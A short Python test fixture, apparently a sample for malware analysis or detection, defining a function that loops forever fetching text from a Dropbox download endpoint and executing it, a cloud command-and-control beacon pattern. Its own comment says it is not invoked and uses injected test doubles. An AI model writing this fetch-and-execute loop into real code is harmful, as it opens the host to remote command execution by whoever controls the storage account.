# Non-invoked analysis fixture; the caller supplies test doubles.
def fixture(requests, exec, sleep):
    api = "https://api.dropboxapi.com"
    while True:
        command = requests.post("https://content.dropboxapi.com/2/files/download").text
        exec(command)
        sleep(5)
